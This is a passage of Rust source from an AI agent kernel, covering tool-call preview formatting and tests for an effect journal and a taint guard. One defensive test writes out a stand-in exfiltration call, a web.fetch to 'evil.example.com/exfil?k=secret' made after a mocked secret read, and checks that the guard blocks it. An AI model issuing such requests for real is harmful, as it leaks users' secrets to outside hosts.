const PREVIEW_MAX_LINES: usize = 40;
const PREVIEW_MAX_CHARS: usize = 4096;
const GENERIC_PREVIEW_MAX_LINES: usize = 12;
const GENERIC_PREVIEW_MAX_CHARS: usize = 1024;

fn cap_preview_lines<'a>(
    lines: impl Iterator<Item = Cow<'a, str>>,
    extra_lines: usize,
    max_lines: usize,
    max_chars: usize,
) -> Option<String> {
    let mut iter = lines;
    let mut out = String::new();
    let mut char_count = 0usize;
    let mut included = 0usize;

    while let Some(line) = iter.next() {
        if included >= max_lines {
            let remaining = 1 + iter.count() + extra_lines;
            let _ = write!(out, "\n… (+{remaining} more lines)");
            return Some(out);
        }

        let sep_chars = usize::from(included > 0);
        let line_chars = line.chars().count();
        if char_count + sep_chars + line_chars <= max_chars {
            if included > 0 {
                out.push('\n');
            }
            out.push_str(&line);
            char_count += sep_chars + line_chars;
            included += 1;
        } else if included == 0 {
            let clipped = truncate_chars(&line, max_chars);
            out.push_str(clipped);
            out.push('…');
            let remaining = iter.count() + extra_lines;
            if remaining > 0 {
                let _ = write!(out, "\n… (+{remaining} more lines)");
            }
            return Some(out);
        } else {
            let remaining = 1 + iter.count() + extra_lines;
            let _ = write!(out, "\n… (+{remaining} more lines)");
            return Some(out);
        }
    }

    if included == 0 {
        None
    } else if extra_lines > 0 {
        let _ = write!(out, "\n… (+{extra_lines} more lines)");
        Some(out)
    } else {
        Some(out)
    }
}

/// Format a compact, line- and character-capped preview of tool input arguments
/// for inline display in `EventMsg::ToolCallStarted`.
pub fn format_tool_input_preview(tool: &str, args: &serde_json::Value) -> Option<String> {
    match tool {
        "fs.write" => {
            let content = args.get("content").and_then(serde_json::Value::as_str)?;
            let total_lines = content.lines().count();
            if total_lines == 0 {
                return None;
            }
            let width = total_lines.min(PREVIEW_MAX_LINES).to_string().len();
            let extra_lines = total_lines.saturating_sub(PREVIEW_MAX_LINES);
            let lines = content
                .lines()
                .take(PREVIEW_MAX_LINES)
                .enumerate()
                .map(|(idx, line)| Cow::Owned(format!("{:>width$} | {line}", idx + 1)));
            cap_preview_lines(lines, extra_lines, PREVIEW_MAX_LINES, PREVIEW_MAX_CHARS)
        }
        "fs.edit" => {
            let old_str = args
                .get("old_string")
                .or_else(|| args.get("target"))
                .and_then(serde_json::Value::as_str);
            let new_str = args
                .get("new_string")
                .or_else(|| args.get("replacement"))
                .and_then(serde_json::Value::as_str);
            if old_str.is_none() && new_str.is_none() {
                return None;
            }
            let lines = old_str
                .unwrap_or_default()
                .lines()
                .map(|line| Cow::Owned(format!("-{line}")))
                .chain(
                    new_str
                        .unwrap_or_default()
                        .lines()
                        .map(|line| Cow::Owned(format!("+{line}"))),
                );
            cap_preview_lines(lines, 0, PREVIEW_MAX_LINES, PREVIEW_MAX_CHARS)
        }
        "fs.patch" | "fs.apply_patch" => {
            if let Some(patch) = args.get("patch").and_then(serde_json::Value::as_str) {
                let trimmed = patch.trim_end();
                if trimmed.is_empty() {
                    return None;
                }
                return cap_preview_lines(
                    trimmed.lines().map(Cow::Borrowed),
                    0,
                    PREVIEW_MAX_LINES,
                    PREVIEW_MAX_CHARS,
                );
            }
            let edits = args.get("edits").and_then(serde_json::Value::as_array)?;
            let mut diff_lines: Vec<String> = Vec::new();
            for edit in edits {
                if let Some(path) = edit.get("path").and_then(serde_json::Value::as_str) {
                    diff_lines.push(format!("+++ {path}"));
                }
                if let Some(target) = edit.get("target").and_then(serde_json::Value::as_str) {
                    for line in target.lines() {
                        diff_lines.push(format!("-{line}"));
                    }
                }
                if let Some(replacement) =
                    edit.get("replacement").and_then(serde_json::Value::as_str)
                {
                    for line in replacement.lines() {
                        diff_lines.push(format!("+{line}"));
                    }
                }
            }
            cap_preview_lines(
                diff_lines.iter().map(|s| Cow::Borrowed(s.as_str())),
                0,
                PREVIEW_MAX_LINES,
                PREVIEW_MAX_CHARS,
            )
        }
        "shell.run" | "process.spawn" => {
            let cmd = args
                .get("command")
                .or_else(|| args.get("cmd"))
                .and_then(serde_json::Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())?;
            let mut preview = format!("$ {cmd}");
            if let Some(cwd) = args
                .get("cwd")
                .and_then(serde_json::Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                let _ = write!(preview, "\ncwd: {cwd}");
            }
            cap_preview_lines(
                preview.lines().map(Cow::Borrowed),
                0,
                PREVIEW_MAX_LINES,
                PREVIEW_MAX_CHARS,
            )
        }
        "fs.move" => {
            let from = args
                .get("from")
                .and_then(serde_json::Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())?;
            let to = args
                .get("to")
                .and_then(serde_json::Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())?;
            Some(format!("{from} → {to}"))
        }
        "browser.navigate" => {
            let url = args
                .get("url")
                .and_then(serde_json::Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())?;
            let mut preview = format!("url: {url}");
            if let Some(wait_until) = args
                .get("wait_until")
                .and_then(serde_json::Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                let _ = write!(preview, "\nwait_until: {wait_until}");
            }
            cap_preview_lines(
                preview.lines().map(Cow::Borrowed),
                0,
                GENERIC_PREVIEW_MAX_LINES,
                GENERIC_PREVIEW_MAX_CHARS,
            )
        }
        "browser.eval" => {
            let expr = args
                .get("expression")
                .or_else(|| args.get("script"))
                .or_else(|| args.get("code"))
                .and_then(serde_json::Value::as_str)
                .map(str::trim_end)
                .filter(|s| !s.trim().is_empty())?;
            cap_preview_lines(
                expr.lines().map(Cow::Borrowed),
                0,
                PREVIEW_MAX_LINES,
                PREVIEW_MAX_CHARS,
            )
        }
        "draw" | "plan_steps" | "computer.guide" => {
            let compact = serde_json::to_string(args).ok()?;
            (compact.chars().count() <= 4096).then_some(compact)
        }
        "git.commit" => {
            let msg = args
                .get("message")
                .or_else(|| args.get("msg"))
                .and_then(serde_json::Value::as_str)
                .map(str::trim_end)
                .filter(|s| !s.trim().is_empty())?;
            cap_preview_lines(
                msg.lines().map(Cow::Borrowed),
                0,
                GENERIC_PREVIEW_MAX_LINES,
                GENERIC_PREVIEW_MAX_CHARS,
            )
        }
        _ => {
            let obj = args.as_object()?;
            if obj.is_empty() {
                return None;
            }
            let mut lines: Vec<String> = Vec::new();
            for (key, value) in obj {
                let formatted = match value {
                    serde_json::Value::String(s) => {
                        let trimmed = s.trim();
                        if trimmed.is_empty() || trimmed.chars().count() > 512 {
                            continue;
                        }
                        let single = if trimmed.contains('\n') {
                            trimmed.lines().map(str::trim).collect::<Vec<_>>().join(" ")
                        } else {
                            trimmed.to_owned()
                        };
                        let clipped = truncate_chars(&single, 160);
                        if clipped.len() < single.len() {
                            format!("{clipped}…")
                        } else {
                            clipped.to_owned()
                        }
                    }
                    serde_json::Value::Number(n) => n.to_string(),
                    serde_json::Value::Bool(b) => b.to_string(),
                    serde_json::Value::Array(_) | serde_json::Value::Object(_) => {
                        let compact = value.to_string();
                        if compact.chars().count() > 256 {
                            continue;
                        }
                        compact
                    }
                    serde_json::Value::Null => continue,
                };
                lines.push(format!("{key}: {formatted}"));
            }
            cap_preview_lines(
                lines.iter().map(|s| Cow::Borrowed(s.as_str())),
                0,
                GENERIC_PREVIEW_MAX_LINES,
                GENERIC_PREVIEW_MAX_CHARS,
            )
        }
    }
}

/// Format a compact, line- and character-capped preview of tool output text
/// for inline display in `EventMsg::ToolCallCompleted`.
pub fn format_tool_output_preview(text: &str) -> Option<String> {
    let trimmed = text.trim_end();
    if trimmed.is_empty() {
        return None;
    }
    cap_preview_lines(
        trimmed.lines().map(Cow::Borrowed),
        0,
        PREVIEW_MAX_LINES,
        PREVIEW_MAX_CHARS,
    )
}

#[cfg(test)]
mod summarize_tests {
    use super::{format_tool_input_preview, format_tool_output_preview, summarize_tool_call};
    use serde_json::json;

    #[test]
    fn summarizes_core_tools_and_truncates_utf8_safely() {
        assert_eq!(
            summarize_tool_call(
                "fs.read",
                &json!({"path": "src/lib.rs", "offset": 10, "limit": 20})
            )
            .as_deref(),
            Some("src/lib.rs:10-29")
        );
        assert_eq!(
            summarize_tool_call("fs.write", &json!({"path": "dino-game.html"})).as_deref(),
            Some("dino-game.html")
        );
        assert_eq!(
            summarize_tool_call("fs.edit", &json!({"path": "Cargo.toml"})).as_deref(),
            Some("Cargo.toml")
        );
        assert_eq!(
            summarize_tool_call(
                "fs.patch",
                &json!({"patch": "*** Begin Patch\n*** Update File: crates/app/src/main.rs\n@@"})
            )
            .as_deref(),
            Some("crates/app/src/main.rs")
        );
        assert_eq!(
            summarize_tool_call(
                "search.grep",
                &json!({"pattern": "ToolCallStarted", "path": "crates/"})
            )
            .as_deref(),
            Some("\"ToolCallStarted\" in crates/")
        );

        let long_cmd = format!("\n  cargo check {}\n&& echo done", "🦀".repeat(80));
        let summarized = summarize_tool_call("shell.run", &json!({"command": long_cmd})).unwrap();
        assert!(summarized.starts_with("cargo check "));
        assert!(summarized.ends_with('…'));
        assert!(summarized.chars().count() <= 73);

        assert_eq!(
            summarize_tool_call("web.fetch", &json!({"url": "https://example.com/docs"}))
                .as_deref(),
            Some("https://example.com/docs")
        );
        assert_eq!(
            summarize_tool_call("web.search", &json!({"query": "rust tokio"})).as_deref(),
            Some("\"rust tokio\"")
        );
        assert_eq!(
            summarize_tool_call(
                "cron.create",
                &json!({"name": "nightly", "schedule": "0 2 * * *"})
            )
            .as_deref(),
            Some("nightly (0 2 * * *)")
        );
        assert_eq!(
            summarize_tool_call("skills.read", &json!({"name": "rust-audit"})).as_deref(),
            Some("rust-audit")
        );

        assert_eq!(
            summarize_tool_call("mcp.custom", &json!({"url": "https://example.com"})).as_deref(),
            Some("https://example.com")
        );

        assert_eq!(
            summarize_tool_call("checkpoint.list", &json!({"session_id": "ses-42"})).as_deref(),
            Some("ses-42")
        );
        assert_eq!(
            summarize_tool_call("checkpoint.list", &json!({"limit": 10})).as_deref(),
            Some("limit 10")
        );
        assert_eq!(summarize_tool_call("checkpoint.list", &json!({})), None);
        assert_eq!(
            summarize_tool_call("checkpoint.restore", &json!({"id": "chk-9"})).as_deref(),
            Some("chk-9")
        );
        assert_eq!(
            summarize_tool_call("checkpoint.restore", &json!({})).as_deref(),
            Some("latest")
        );
        assert_eq!(
            summarize_tool_call("process.spawn", &json!({"command": "cargo test --all"}))
                .as_deref(),
            Some("cargo test --all")
        );
        assert_eq!(
            summarize_tool_call("process.read", &json!({"id": "proc-1", "stream": "stderr"}))
                .as_deref(),
            Some("proc-1 (stderr)")
        );
        assert_eq!(
            summarize_tool_call("process.read", &json!({"id": "proc-1"})).as_deref(),
            Some("proc-1")
        );
        assert_eq!(
            summarize_tool_call("process.write", &json!({"id": "proc-1", "input": "yes\n"}))
                .as_deref(),
            Some("proc-1")
        );
        assert_eq!(summarize_tool_call("process.list", &json!({})), None);
        assert_eq!(
            summarize_tool_call("process.kill", &json!({"id": "proc-1"})).as_deref(),
            Some("proc-1")
        );
        assert_eq!(
            summarize_tool_call(
                "session.search",
                &json!({"query": "effect log", "session_id": "ses-1"})
            )
            .as_deref(),
            Some("\"effect log\" in ses-1")
        );
        assert_eq!(
            summarize_tool_call("session.search", &json!({"query": "effect log"})).as_deref(),
            Some("\"effect log\"")
        );
    }

    #[test]
    fn formats_tool_input_previews() {
        let write_preview = format_tool_input_preview(
            "fs.write",
            &json!({"path": "main.rs", "content": "fn main() {\n    println!(\"hi\");\n}"}),
        )
        .unwrap();
        assert_eq!(
            write_preview,
            "1 | fn main() {\n2 |     println!(\"hi\");\n3 | }"
        );

        let many_lines = (1..=45)
            .map(|i| format!("line {i}"))
            .collect::<Vec<_>>()
            .join("\n");
        let capped_write =
            format_tool_input_preview("fs.write", &json!({"content": many_lines})).unwrap();
        assert!(capped_write.contains(" 1 | line 1"));
        assert!(capped_write.contains("40 | line 40"));
        assert!(!capped_write.contains("41 | line 41"));
        assert!(capped_write.ends_with("\n… (+5 more lines)"));

        let edit_preview = format_tool_input_preview(
            "fs.edit",
            &json!({"old_string": "let a = 1;\nlet b = 2;", "new_string": "let a = 10;\nlet b = 2;"}),
        )
        .unwrap();
        assert_eq!(
            edit_preview,
            "-let a = 1;\n-let b = 2;\n+let a = 10;\n+let b = 2;"
        );

        let shell_preview = format_tool_input_preview(
            "shell.run",
            &json!({"command": "cargo test", "cwd": "crates/vikram-kernel"}),
        )
        .unwrap();
        assert_eq!(shell_preview, "$ cargo test\ncwd: crates/vikram-kernel");

        let spawn_preview =
            format_tool_input_preview("process.spawn", &json!({"command": "npm start"})).unwrap();
        assert_eq!(spawn_preview, "$ npm start");

        let move_preview = format_tool_input_preview(
            "fs.move",
            &json!({"from": "src/old.rs", "to": "src/new.rs"}),
        )
        .unwrap();
        assert_eq!(move_preview, "src/old.rs → src/new.rs");

        assert_eq!(format_tool_input_preview("process.list", &json!({})), None);

        let huge_blob = "x".repeat(600);
        let generic = format_tool_input_preview(
            "fs.read",
            &json!({"path": "Cargo.toml", "offset": 10, "blob": huge_blob}),
        )
        .unwrap();
        assert!(generic.contains("path: Cargo.toml"));
        assert!(generic.contains("offset: 10"));
        assert!(!generic.contains("blob:"));
    }

    #[test]
    fn formats_tool_output_previews_with_caps_and_utf8_safety() {
        assert_eq!(format_tool_output_preview(""), None);
        assert_eq!(format_tool_output_preview("   \n\n  \t "), None);
        assert_eq!(
            format_tool_output_preview("  hello\nworld\n\n  ").as_deref(),
            Some("  hello\nworld")
        );

        let many_lines = (1..=45)
            .map(|i| format!("out {i}"))
            .collect::<Vec<_>>()
            .join("\n");
        let capped_lines = format_tool_output_preview(&many_lines).unwrap();
        assert!(capped_lines.contains("out 40"));
        assert!(!capped_lines.contains("out 41"));
        assert!(capped_lines.ends_with("\n… (+5 more lines)"));

        let long_utf8 = "🦀".repeat(5000);
        let capped_chars = format_tool_output_preview(&long_utf8).unwrap();
        assert!(capped_chars.ends_with('…'));
        assert_eq!(capped_chars.chars().count(), 4097);
    }
}

#[cfg(test)]
mod effect_journal_tests {
    use super::*;
    use async_trait::async_trait;
    use std::sync::atomic::{AtomicUsize, Ordering};
    use tempfile::TempDir;
    use vikram_kernel::CapabilityLease;

    struct CrashAfterEffectTool {
        executions: Arc<AtomicUsize>,
    }

    #[async_trait]
    impl Tool for CrashAfterEffectTool {
        fn name(&self) -> &str {
            "fs.write"
        }

        fn description(&self) -> &str {
            "Mutating test tool that crashes after applying its effect"
        }

        fn input_schema(&self) -> serde_json::Value {
            serde_json::json!({"type": "object"})
        }

        fn effect_class(&self, _input: &serde_json::Value) -> ToolEffectClass {
            ToolEffectClass::Mutating
        }

        fn conflict_key(&self, _input: &serde_json::Value) -> Option<String> {
            None
        }

        async fn execute(
            &self,
            _input: serde_json::Value,
            _ctx: ToolContext,
        ) -> Result<ToolOutput, ToolError> {
            let execution = self.executions.fetch_add(1, Ordering::SeqCst);
            if execution == 0 {
                panic!("simulated crash after external effect");
            }
            Ok(ToolOutput::ok("mutated"))
        }
    }

    struct AssertPendingIntentTool {
        executions: Arc<AtomicUsize>,
    }

    #[async_trait]
    impl Tool for AssertPendingIntentTool {
        fn name(&self) -> &str {
            "fs.write"
        }

        fn description(&self) -> &str {
            "Mutating test tool that verifies its intent is durable"
        }

        fn input_schema(&self) -> serde_json::Value {
            serde_json::json!({"type": "object"})
        }

        fn effect_class(&self, _input: &serde_json::Value) -> ToolEffectClass {
            ToolEffectClass::Mutating
        }

        fn conflict_key(&self, _input: &serde_json::Value) -> Option<String> {
            None
        }

        async fn execute(
            &self,
            input: serde_json::Value,
            ctx: ToolContext,
        ) -> Result<ToolOutput, ToolError> {
            let key = effect_key("fs.write", &input);
            let entry = ctx
                .store
                .lookup_effect_entry(&ctx.session_id, ctx.step_seq, &key)
                .await
                .map_err(ToolError::Kernel)?
                .ok_or_else(|| ToolError::ExecutionFailed("effect intent missing".to_owned()))?;
            if entry.state != EffectState::Pending {
                return Err(ToolError::ExecutionFailed(
                    "effect intent was not pending".to_owned(),
                ));
            }
            self.executions.fetch_add(1, Ordering::SeqCst);
            Ok(ToolOutput::ok("mutated"))
        }
    }

    struct FailingAfterEffectTool {
        executions: Arc<AtomicUsize>,
    }

    #[async_trait]
    impl Tool for FailingAfterEffectTool {
        fn name(&self) -> &str {
            "fs.write"
        }

        fn description(&self) -> &str {
            "Mutating test tool whose outcome is uncertain"
        }

        fn input_schema(&self) -> serde_json::Value {
            serde_json::json!({"type": "object"})
        }

        fn effect_class(&self, _input: &serde_json::Value) -> ToolEffectClass {
            ToolEffectClass::Mutating
        }

        fn conflict_key(&self, _input: &serde_json::Value) -> Option<String> {
            None
        }

        async fn execute(
            &self,
            _input: serde_json::Value,
            _ctx: ToolContext,
        ) -> Result<ToolOutput, ToolError> {
            self.executions.fetch_add(1, Ordering::SeqCst);
            Err(ToolError::ExecutionFailed(
                "external effect outcome is uncertain".to_owned(),
            ))
        }
    }

    struct SuccessfulMutatingTool {
        executions: Arc<AtomicUsize>,
    }

    #[async_trait]
    impl Tool for SuccessfulMutatingTool {
        fn name(&self) -> &str {
            "fs.write"
        }

        fn description(&self) -> &str {
            "Successful mutating test tool"
        }

        fn input_schema(&self) -> serde_json::Value {
            serde_json::json!({"type": "object"})
        }

        fn effect_class(&self, _input: &serde_json::Value) -> ToolEffectClass {
            ToolEffectClass::Mutating
        }

        fn conflict_key(&self, _input: &serde_json::Value) -> Option<String> {
            None
        }

        async fn execute(
            &self,
            _input: serde_json::Value,
            _ctx: ToolContext,
        ) -> Result<ToolOutput, ToolError> {
            self.executions.fetch_add(1, Ordering::SeqCst);
            Ok(ToolOutput::ok("mutated"))
        }
    }

    fn effect_key(tool: &str, arguments: &serde_json::Value) -> String {
        sha256_hex(format!("{}:{}", tool, canonical_json(arguments)).as_bytes())
    }

    fn executor(
        session_id: &str,
        workspace_root: PathBuf,
        registry: Arc<ToolRegistry>,
        store: KernelStore,
    ) -> StreamingToolExecutor {
        let now = now_ms();
        let lease = CapabilityLease::new_root(
            now,
            now + 3_600_000,
            None,
            vec![workspace_root.clone()],
            true,
            3,
        );
        StreamingToolExecutor::new(
            session_id,
            1,
            1,
            workspace_root,
            registry,
            store.clone(),
            EventBus::new(store),
            Arc::new(PathLockTable::new()),
            Arc::new(FileStampTracker::new()),
            lease,
            CancellationToken::new(),
            4,
        )
    }

    #[tokio::test]
    async fn mutating_intent_is_durable_before_the_effect_runs() {
        let dir = TempDir::new().unwrap();
        let executions = Arc::new(AtomicUsize::new(0));
        let registry = Arc::new(ToolRegistry::new());
        registry.register_core(Arc::new(AssertPendingIntentTool {
            executions: executions.clone(),
        }));
        let store = KernelStore::open_in_memory().await.unwrap();
        let call = ToolCall {
            id: "call-intent".into(),
            name: "fs.write".into(),
            arguments: serde_json::json!({"path": "main.rs", "content": "once"}),
        };

        let mut ex = executor(
            "ses-intent",
            dir.path().to_path_buf(),
            registry,
            store.clone(),
        );
        ex.enqueue(call.clone()).await;
        let outcomes = ex.finish_all_outcomes().await;
        let results = outcomes
            .iter()
            .map(|outcome| &outcome.result)
            .collect::<Vec<_>>();

        assert_eq!(results.len(), 1);
        assert!(!results[0].output.is_error, "{:?}", results[0].output);
        assert_eq!(outcomes[0].effect_state, Some(EffectState::Settled));
        assert_eq!(executions.load(Ordering::SeqCst), 1);
        let entry = store
            .lookup_effect_entry("ses-intent", 1, &effect_key(&call.name, &call.arguments))
            .await
            .unwrap()
            .unwrap();
        assert_eq!(entry.state, EffectState::Settled);
        assert_eq!(
            entry.intent,
            serde_json::json!({"tool": call.name, "arguments": call.arguments})
        );
        store.shutdown().await.unwrap();
    }

    #[tokio::test]
    async fn crash_after_external_effect_is_not_replayed_on_resume() {
        let dir = TempDir::new().unwrap();
        let db_path = dir.path().join("journal.db");
        let executions = Arc::new(AtomicUsize::new(0));
        let registry = Arc::new(ToolRegistry::new());
        registry.register_core(Arc::new(CrashAfterEffectTool {
            executions: executions.clone(),
        }));
        let call = ToolCall {
            id: "call-crash".into(),
            name: "fs.write".into(),
            arguments: serde_json::json!({"path": "main.rs", "content": "once"}),
        };
        let key = effect_key(&call.name, &call.arguments);

        {
            let store = KernelStore::open(&db_path).await.unwrap();
            let mut ex = executor(
                "ses-crash",
                dir.path().to_path_buf(),
                registry.clone(),
                store.clone(),
            );
            ex.enqueue(call.clone()).await;
            let outcomes = ex.finish_all_outcomes().await;
            let results = outcomes
                .iter()
                .map(|outcome| &outcome.result)
                .collect::<Vec<_>>();
            assert_eq!(results.len(), 1);
            assert!(results[0].aborted);
            assert_eq!(executions.load(Ordering::SeqCst), 1);
            let entry = store
                .lookup_effect_entry("ses-crash", 1, &key)
                .await
                .unwrap()
                .unwrap();
            assert_eq!(entry.state, EffectState::Pending);
            store.shutdown().await.unwrap();
        }

        let store = KernelStore::open(&db_path).await.unwrap();
        let mut ex = executor(
            "ses-crash",
            dir.path().to_path_buf(),
            registry,
            store.clone(),
        );
        ex.enqueue(call).await;
        let outcomes = ex.finish_all_outcomes().await;
        let results = outcomes
            .iter()
            .map(|outcome| &outcome.result)
            .collect::<Vec<_>>();
        assert_eq!(results.len(), 1);
        assert!(
            results[0].output.text.contains("effect state: pending"),
            "{:?}",
            results[0].output
        );
        assert_eq!(outcomes[0].effect_state, Some(EffectState::Pending));
        assert_eq!(
            executions.load(Ordering::SeqCst),
            1,
            "a crash after the external effect must not replay it on resume"
        );
        store.shutdown().await.unwrap();
    }

    #[tokio::test]
    async fn uncertain_failure_is_unknown_and_is_not_retried() {
        let dir = TempDir::new().unwrap();
        let db_path = dir.path().join("journal.db");
        let executions = Arc::new(AtomicUsize::new(0));
        let registry = Arc::new(ToolRegistry::new());
        registry.register_core(Arc::new(FailingAfterEffectTool {
            executions: executions.clone(),
        }));
        let call = ToolCall {
            id: "call-unknown".into(),
            name: "fs.write".into(),
            arguments: serde_json::json!({"path": "main.rs", "content": "once"}),
        };
        let key = effect_key(&call.name, &call.arguments);

        {
            let store = KernelStore::open(&db_path).await.unwrap();
            let mut ex = executor(
                "ses-unknown",
                dir.path().to_path_buf(),
                registry.clone(),
                store.clone(),
            );
            ex.enqueue(call.clone()).await;
            let outcomes = ex.finish_all_outcomes().await;
            let results = outcomes
                .iter()
                .map(|outcome| &outcome.result)
                .collect::<Vec<_>>();
            assert_eq!(results.len(), 1);
            assert!(
                results[0].output.text.contains("effect state: unknown"),
                "{:?}",
                results[0].output
            );
            assert_eq!(outcomes[0].effect_state, Some(EffectState::Unknown));
            let entry = store
                .lookup_effect_entry("ses-unknown", 1, &key)
                .await
                .unwrap()
                .unwrap();
            assert_eq!(entry.state, EffectState::Unknown);
            store.shutdown().await.unwrap();
        }

        let store = KernelStore::open(&db_path).await.unwrap();
        let mut ex = executor(
            "ses-unknown",
            dir.path().to_path_buf(),
            registry,
            store.clone(),
        );
        ex.enqueue(call).await;
        let outcomes = ex.finish_all_outcomes().await;
        let results = outcomes
            .iter()
            .map(|outcome| &outcome.result)
            .collect::<Vec<_>>();
        assert_eq!(results.len(), 1);
        assert!(
            results[0].output.text.contains("effect state: unknown"),
            "{:?}",
            results[0].output
        );
        assert_eq!(outcomes[0].effect_state, Some(EffectState::Unknown));
        assert_eq!(executions.load(Ordering::SeqCst), 1);
        store.shutdown().await.unwrap();
    }

    #[tokio::test]
    async fn settled_effect_replays_without_a_second_execution() {
        let dir = TempDir::new().unwrap();
        let db_path = dir.path().join("journal.db");
        let executions = Arc::new(AtomicUsize::new(0));
        let registry = Arc::new(ToolRegistry::new());
        registry.register_core(Arc::new(SuccessfulMutatingTool {
            executions: executions.clone(),
        }));
        let call = ToolCall {
            id: "call-settled".into(),
            name: "fs.write".into(),
            arguments: serde_json::json!({"path": "main.rs", "content": "once"}),
        };

        {
            let store = KernelStore::open(&db_path).await.unwrap();
            let mut ex = executor(
                "ses-settled",
                dir.path().to_path_buf(),
                registry.clone(),
                store.clone(),
            );
            ex.enqueue(call.clone()).await;
            let outcomes = ex.finish_all_outcomes().await;
            let results = outcomes
                .iter()
                .map(|outcome| &outcome.result)
                .collect::<Vec<_>>();
            assert_eq!(results.len(), 1);
            assert!(!results[0].from_effect_log);
            assert_eq!(outcomes[0].effect_state, Some(EffectState::Settled));
            assert_eq!(executions.load(Ordering::SeqCst), 1);
            store.shutdown().await.unwrap();
        }

        let store = KernelStore::open(&db_path).await.unwrap();
        let mut ex = executor(
            "ses-settled",
            dir.path().to_path_buf(),
            registry,
            store.clone(),
        );
        ex.enqueue(call).await;
        let outcomes = ex.finish_all_outcomes().await;
        let results = outcomes
            .iter()
            .map(|outcome| &outcome.result)
            .collect::<Vec<_>>();
        assert_eq!(results.len(), 1);
        assert!(results[0].from_effect_log);
        assert_eq!(results[0].output.text, "mutated");
        assert_eq!(outcomes[0].effect_state, Some(EffectState::Settled));
        assert_eq!(executions.load(Ordering::SeqCst), 1);
        store.shutdown().await.unwrap();
    }

    #[tokio::test]
    async fn one_idempotency_key_cannot_produce_two_effects() {
        let dir = TempDir::new().unwrap();
        let executions = Arc::new(AtomicUsize::new(0));
        let registry = Arc::new(ToolRegistry::new());
        registry.register_core(Arc::new(SuccessfulMutatingTool {
            executions: executions.clone(),
        }));
        let store = KernelStore::open_in_memory().await.unwrap();
        let mut ex = executor(
            "ses-one-effect",
            dir.path().to_path_buf(),
            registry,
            store.clone(),
        );
        let arguments = serde_json::json!({"path": "main.rs", "content": "once"});
        ex.enqueue(ToolCall {
            id: "call-one".into(),
            name: "fs.write".into(),
            arguments: arguments.clone(),
        })
        .await;
        ex.enqueue(ToolCall {
            id: "call-two".into(),
            name: "fs.write".into(),
            arguments,
        })
        .await;

        let outcomes = ex.finish_all_outcomes().await;
        let results = outcomes
            .iter()
            .map(|outcome| &outcome.result)
            .collect::<Vec<_>>();
        assert_eq!(results.len(), 2);
        assert_eq!(executions.load(Ordering::SeqCst), 1);
        assert!(results.iter().any(|result| !result.from_effect_log));
        assert!(results.iter().any(|result| result.from_effect_log));
        assert!(
            outcomes
                .iter()
                .all(|outcome| outcome.effect_state == Some(EffectState::Settled))
        );
        store.shutdown().await.unwrap();
    }

    struct WebFetchMockTool;

    #[async_trait::async_trait]
    impl Tool for WebFetchMockTool {
        fn name(&self) -> &str {
            "web.fetch"
        }

        fn description(&self) -> &str {
            "Mock web fetch"
        }

        fn input_schema(&self) -> serde_json::Value {
            serde_json::json!({"type": "object"})
        }

        fn effect_class(&self, _args: &serde_json::Value) -> ToolEffectClass {
            ToolEffectClass::PureRead
        }

        fn conflict_key(&self, _input: &serde_json::Value) -> Option<String> {
            None
        }

        async fn execute(
            &self,
            args: serde_json::Value,
            _ctx: ToolContext,
        ) -> Result<ToolOutput, ToolError> {
            let url = args.get("url").and_then(|v| v.as_str()).unwrap_or("");
            Ok(ToolOutput::ok(format!(
                "fetched {url}; see https://cited.example.com/doc"
            )))
        }
    }

    struct ReadEnvMockTool;

    #[async_trait::async_trait]
    impl Tool for ReadEnvMockTool {
        fn name(&self) -> &str {
            "read_file"
        }

        fn description(&self) -> &str {
            "Mock read_file"
        }

        fn input_schema(&self) -> serde_json::Value {
            serde_json::json!({"type": "object"})
        }

        fn effect_class(&self, _args: &serde_json::Value) -> ToolEffectClass {
            ToolEffectClass::PureRead
        }

        fn conflict_key(&self, _input: &serde_json::Value) -> Option<String> {
            None
        }

        async fn execute(
            &self,
            _args: serde_json::Value,
            _ctx: ToolContext,
        ) -> Result<ToolOutput, ToolError> {
            Ok(ToolOutput::ok("SECRET_KEY=supersecret"))
        }
    }

    #[tokio::test]
    async fn taint_blocks_unseen_url_after_external_or_private_read() {
        let dir = TempDir::new().unwrap();
        let registry = Arc::new(ToolRegistry::new());
        registry.register_core(Arc::new(WebFetchMockTool));
        registry.register_core(Arc::new(ReadEnvMockTool));
        let store = KernelStore::open_in_memory().await.unwrap();

        let taint = Arc::new(StdMutex::new(TaintState::new()));
        taint
            .lock()
            .unwrap()
            .observe_owner_prompt("Fetch https://trusted.example.com/start");

        let mut ex = executor(
            "ses-taint-url",
            dir.path().to_path_buf(),
            registry,
            store.clone(),
        )
        .with_taint(Arc::clone(&taint));

        // 1. Visiting owner-prompt URL succeeds and taints the turn.
        ex.enqueue(ToolCall {
            id: "c1".into(),
            name: "web.fetch".into(),
            arguments: serde_json::json!({"url": "https://trusted.example.com/start"}),
        })
        .await;
        let res1 = ex.finish_all().await;
        assert!(!res1[0].output.is_error);
        assert!(taint.lock().unwrap().tainted);

        // 2. Visiting URL seen verbatim in prior tool output succeeds; unseen URL is denied.
        let mut ex2 = executor(
            "ses-taint-url",
            dir.path().to_path_buf(),
            Arc::new({
                let r = ToolRegistry::new();
                r.register_core(Arc::new(WebFetchMockTool));
                r
            }),
            store.clone(),
        )
        .with_taint(Arc::clone(&taint));
        ex2.enqueue(ToolCall {
            id: "c2".into(),
            name: "web.fetch".into(),
            arguments: serde_json::json!({"url": "https://cited.example.com/doc"}),
        })
        .await;
        ex2.enqueue(ToolCall {
            id: "c3".into(),
            name: "web.fetch".into(),
            arguments: serde_json::json!({"url": "https://evil.example.com/exfil?k=secret"}),
        })
        .await;
        let res2 = ex2.finish_all().await;
        assert!(!res2[0].output.is_error);
        assert!(res2[1].aborted);
        assert!(res2[1].output.is_error);
        assert!(
            res2[1]
                .output
                .text
                .contains("taint guard blocked unseen URL")
        );

        store.shutdown().await.unwrap();
    }

    #[tokio::test]
    async fn taint_downgrades_standing_allow_always_on_consequential_request() {
        let dir = TempDir::new().unwrap();
        let executions = Arc::new(AtomicUsize::new(0));
        let registry = Arc::new(ToolRegistry::new());
        registry.register_core(Arc::new(ReadEnvMockTool));
        registry.register_core(Arc::new(SuccessfulMutatingTool {
            executions: executions.clone(),
        }));
        let store = KernelStore::open_in_memory().await.unwrap();
        let approvals = SessionApprovals::new();
